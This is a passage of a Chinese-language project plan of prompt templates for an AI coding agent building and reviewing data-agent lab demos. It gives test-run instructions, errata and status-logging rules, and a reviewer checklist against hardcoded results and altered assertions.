4. 同一 WSL 克隆，DATA_AGENT_ENGINE=compat，run_all.py --clean --engine compat。同样只允许 native_duckdb 实验 SKIP。

任一组合出现 FAIL，或原生不是 18/18，把现象写入 demos/labs/PLAN_FEEDBACK.md 并停下。不要为了让数字对齐去改断言或改第 12.4 节。降级模式下断言条数与原生不同时，记入 STATUS，不要改测试。未跑的组合不要写成已验证。

勘误只改 demos/labs/ERRATA.md。保留已有 ERR-01。把 LAB_PLAN.md 附录 A 里尚未写入的条目补进去，每条包含书稿位置、差异、实验采用口径。不要改 book/，也不要改附录 A。实现中没有新发现时，不要编造条目。

STATUS.md 追加一条，写明四个组合的解释器和结果，并写明代码与文档已齐、版本标签未打、读者试做未做。

不要修改实验行为。做完即停。
```

---

## 提示词 P4：收束阶段（WI-40 至 WI-44）

LAB-16、DEMO-02、WI-42 与 WI-43 已签收。WI-44 用提示词 WI-44。

```text
本轮不要执行。WI-44 已有单独提示词。不要在这里重写总 README，也不要打 v1.0 标签。
```

---

## 提示词 R：复核（另开会话，用于检查某个工作项）

```text
你是复核者，只检查不修改代码。工作目录：d:\humanchao\AI实验\google-data-agent-architecture

复核对象：<WI>（<LAB>）。

1. 阅读 demos/LAB_PLAN.md 中该实验的规格卡、第 10 节完成标准、第 12.4 节关键值，以及 PLAN_FEEDBACK.md 中与该工作项相关的已确认条目。
2. 阅读 demos/labs/ 下该实验的代码、测试、README，以及 STATUS.md 中的自查记录。
3. 自 WI-33 起，实际运行该实验和它的测试只做 Windows 原生 DuckDB 一轮，不要只看自查记录。WI-32 及更早的复核仍按该工作项签收时的组合。
4. 逐条检查并给出 通过 / 不通过 / 无法验证：
   - 规格卡中基线、机制、边界、动手练习、证据声明是否全部实现
   - 第 10 节每一条完成标准
   - 第 12.4 节每个关键值是否被测试断言，且断言值与表一致
   - 是否存在写死的结论、裸 assert、写死的 PASS
   - 反事实测试是否真的关闭了机制（阅读测试代码确认，不只看测试名）
   - README 练习的预期结果是否与实际运行一致
   - 是否修改了 demos/labs-r1/、book/、demos/LAB_PLAN.md
5. 输出复核报告：每条结论附证据（命令输出摘要或代码位置）。不通过的条目给出具体修改建议。最后一行写 "REVIEW_VERDICT: PASS" 或 "REVIEW_VERDICT: FAIL (<n> 项不通过)"。
```
